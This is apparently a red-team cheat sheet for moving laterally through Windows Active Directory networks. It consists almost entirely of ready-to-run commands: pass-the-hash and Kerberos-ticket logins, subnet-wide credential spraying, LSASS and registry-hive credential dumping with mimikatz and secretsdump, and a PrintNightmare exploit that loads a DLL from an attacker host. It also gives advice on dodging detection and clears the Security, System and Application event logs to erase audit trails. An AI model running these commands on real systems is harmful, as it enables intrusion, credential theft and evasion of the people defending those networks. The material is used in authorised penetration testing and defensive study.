# AD Lateral Movement — Protocol × Credential Matrix

---

## Quick selection matrix

| Have | Target OS | SMB signing | Best method | Tool |
|------|-----------|-------------|-------------|------|
| Plaintext | Windows | any | WinRM or SMB | evil-winrm, impacket-wmiexec |
| NTLM hash | Windows | disabled | Pass-the-hash SMB | impacket-wmiexec -hashes |
| NTLM hash | Windows | enabled | Pass-the-hash WinRM | evil-winrm -H |
| Kerberos TGT | Windows | any | Pass-the-ticket | impacket -k -no-pass |
| Plaintext | Linux | — | SSH | ssh |
| NTLM hash | Linux | — | SSH (if key reuse) | unlikely — crack first |
| Kerberos ticket | Windows (admin) | any | WMI or SMBExec | impacket -k |

---

## SMB lateral movement patterns

```bash
# Test access
nxc smb <target> -u user -p pass                       # login test
nxc smb <target> -u user -H :NTLMHASH                  # pass-the-hash
nxc smb <target> -u <user> -p <pass> -x "whoami"       # command execution
nxc smb <subnet>/24 -u <user> -p <pass> --local-auth   # spray with local creds

# Command execution variants (quietest to loudest)
impacket-wmiexec domain/user:pass@<target>            # WMI — no service created, temp output file only
impacket-atexec domain/user:pass@<target> "cmd"       # scheduled task created/deleted per command (4698/4699)
impacket-smbexec domain/user:pass@<target>            # service created/deleted per command (7045/4697), bat + output file
impacket-psexec domain/user:pass@<target>             # uploads service binary, SYSTEM via service creation (loud)

# Pass-the-hash
impacket-wmiexec -hashes :NTLM domain/user@<target>
impacket-psexec -hashes :NTLM domain/user@<target>

# Spray local admin hash across subnet
nxc smb <subnet>/24 -u Administrator -H :NTLM --local-auth
```

---

## WinRM lateral movement patterns

```bash
# Port 5985 (HTTP) or 5986 (HTTPS)
# evil-winrm (5985/5986 open, user in Remote Management Users)
evil-winrm -i <target> -u user -p pass
evil-winrm -i <target> -u user -H <ntlm_hash>   # pass-the-hash

# Upload/download files
evil-winrm> upload /local/file.exe C:\Windows\Temp\file.exe
evil-winrm> download C:\path\file.txt /local/

# Load PowerShell modules
evil-winrm -i <target> -u user -p pass -s /path/to/scripts/
evil-winrm> PowerSploit.ps1   # load from scripts dir

# Run with Kerberos ticket
evil-winrm -i <target> -u user -r domain.local -k   # requires /etc/krb5.conf set
```

### WinRM over Kerberos from Linux — gotchas

Authenticating WinRM with a Kerberos ticket from a Linux attack host repeatedly fails on SPN and endpoint issues. Fixes:

- **Use the FQDN, never the IP**, with `-i` — Kerberos needs the SPN `HTTP/<fqdn>`.
- **`KDC_ERR_S_PRINCIPAL_UNKNOWN` / "Server not found in Kerberos database"**: the client canonicalised the hostname into a wrong SPN. Set `dns_canonicalize_hostname = false` in `/etc/krb5.conf` `[libdefaults]`.
- **SPN service class is `HTTP`, not `WSMAN`.** Tools defaulting to `WSMAN/<host>` get principal-unknown — with pypsrp set `negotiate_service="HTTP"`. Confirm the SPN is issuable: `getST.py -k -no-pass -spn HTTP/<fqdn> -dc-ip <DC> DOMAIN/user`.
- **HTTPS (5986) + `Access is denied` (WSManFault Code 5) on shell create**: the WinRS `cmd` endpoint is denied while the PSRP/PowerShell endpoint is allowed. Run PowerShell (PSRP), not `cmd`.
- **evil-winrm's interactive REPL wedges** under non-tty/agent control (Reline `quoting_detection_proc` warning, no command echo). For non-interactive use, drive PSRP directly:

```python
from pypsrp.client import Client          # ships in the python netexec uses
c = Client("dc01.corp.local", auth="kerberos", negotiate_service="HTTP",
           ssl=True, cert_validation=False)
out, streams, had_err = c.execute_ps("whoami; hostname; type C:\\Users\\svc_bkp\\Documents\\creds.xml")
```
Wrap the whole call in `faketime '+Xh'` if the DC clock skews (see `kerberos-only-and-badsuccessor.md` clock-skew matrix).

---

## RDP lateral movement patterns

```bash
# xfreerdp
xfreerdp /u:user /p:pass /v:<target>
xfreerdp /u:user /pth:<ntlm_hash> /v:<target>    # restricted admin mode (RDP PTH)
xfreerdp /u:user /p:pass /v:<target> /dynamic-resolution /drive:share,/tmp/

# Enable restricted admin on target (requires existing admin access)
impacket-wmiexec domain/user:pass@<target> "reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f"
```

---

## DCOM lateral movement

More stealthy than SMBExec/PSExec — uses Windows COM infrastructure.

```bash
# impacket dcomexec
impacket-dcomexec domain/user:pass@<target>
impacket-dcomexec -object MMC20 domain/user:pass@<target>

# Objects: MMC20 (default), ShellWindows, ShellBrowserWindow
# MMC20: most compatible; ShellWindows: requires interactive session
```

---

## WMI lateral movement

```powershell
# From Windows — standard WMI exec
Invoke-WmiMethod -ComputerName <target> -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c <cmd>" -Credential $cred

# wmicexec via impacket (Linux)
impacket-wmiexec domain/user:pass@<target> "powershell -enc <b64_cmd>"
```

---

## MSSQL lateral movement

```bash
# Enumerate SQL instances via PowerUpSQL
Import-Module .\PowerUpSQL.ps1
Get-SQLInstanceDomain

# Login and enable xp_cmdshell
Get-SQLQuery -Instance "<host>,1433" -username "domain\user" -password "pass" -query 'Select @@version'

# impacket mssqlclient
impacket-mssqlclient domain.local/user:pass@<target> -windows-auth
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
```

BloodHound Cypher query for SQL admin paths:
```cypher
MATCH p1=shortestPath((u1:User)-[r1:MemberOf*1..]->(g1:Group)) MATCH p2=(u1)-[:SQLAdmin*1..]->(c:Computer) RETURN p2
```

See `offensive-tools/windows/netexec/`, `offensive-tools/windows/evil-winrm/`, `offensive-tools/windows/impacket/`.

---

## Credential extraction (post local-admin)

Once local admin on a host, dump credentials to pivot further.

```bash
# LSASS dump via procdump (SysInternals — less suspicious than mimikatz on disk)
procdump64.exe -ma lsass.exe C:\Windows\Temp\lsass.dmp
# Parse offline with mimikatz
.\mimikatz.exe "sekurlsa::minidump lsass.dmp" "sekurlsa::logonpasswords" "exit"

# Mimikatz live (requires SeDebugPrivilege)
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# Credential Manager stored creds
.\mimikatz.exe "privilege::debug" "sekurlsa::credman" "exit"
# or: vault::cred

# Enable WDigest cleartext caching (requires reboot or new logon)
reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1
# After next logon, sekurlsa::logonpasswords will show cleartext passwords

# Registry SAM/SYSTEM/SECURITY dump (offline cracking — avoids touching LSASS)
reg.exe save hklm\sam C:\Windows\Temp\sam.save
reg.exe save hklm\system C:\Windows\Temp\system.save
reg.exe save hklm\security C:\Windows\Temp\security.save
# Crack offline:
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL

# LSA Secrets — high-value targets (from SECURITY + SYSTEM hive dump above):
#   DefaultPassword  → AutoLogon plaintext credential (check Winlogon registry first)
#   $MACHINE.ACC     → machine account NTLM hash (useful for S4U, relay)
#   _SC_<svcname>    → service account passwords
#   DPAPI_SYSTEM     → DPAPI master key decryption
#   NL$KM            → cached domain logon encryption key
# Check AutoLogon before hive dump (faster):
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultDomainName

# nxc — remote credential dump (SAM, LSA, NTDS)
nxc smb <target> -u admin -p pass --sam       # local SAM hashes
nxc smb <target> -u admin -p pass --lsa       # LSA secrets (includes DefaultPassword)
nxc smb <dc_ip> -u admin -p pass --ntds       # NTDS.dit (DA required)
```

---

## PrintNightmare (CVE-2021-34527)

```bash
impacket-rpcdump <target> | grep -i spoolsv  # verify spooler
python3 CVE-2021-34527.py domain.local/user:pass@<target> '\\<attacker_ip>\share\evil.dll'
```

---

## Detection signatures to avoid

| Method | Detection source | Avoid by |
|--------|-----------------|----------|
| PSExec | Service creation + ADMIN$ write | Use WMIExec instead |
| WMIExec | WMI event 4688 + unusual parent | Time writes to low-traffic hours |
| Rubeus in memory | LSASS access, unusual process | Use Rubeus from trusted parent |
| BloodHound full collection | LDAP query volume | Use stealth mode `-c DCOnly` first |
| Responder | NBT-NS / MDNS responses | — |
| Golden ticket | TGT with unusual lifetime, wrong RC4 etype | Use AES256 ticket, match normal lifetime |

---

## Cleaning up after lateral movement

```powershell
# Remove added local accounts
net user backdoor /delete
Remove-LocalUser -Name "backdoor"

# Remove registry persistence
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v WindowsUpdate /f

# Clear PowerShell history
Remove-Item "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"

# Clear event logs (destroys the host's audit trail)
wevtutil cl Security
wevtutil cl System
wevtutil cl Application
```
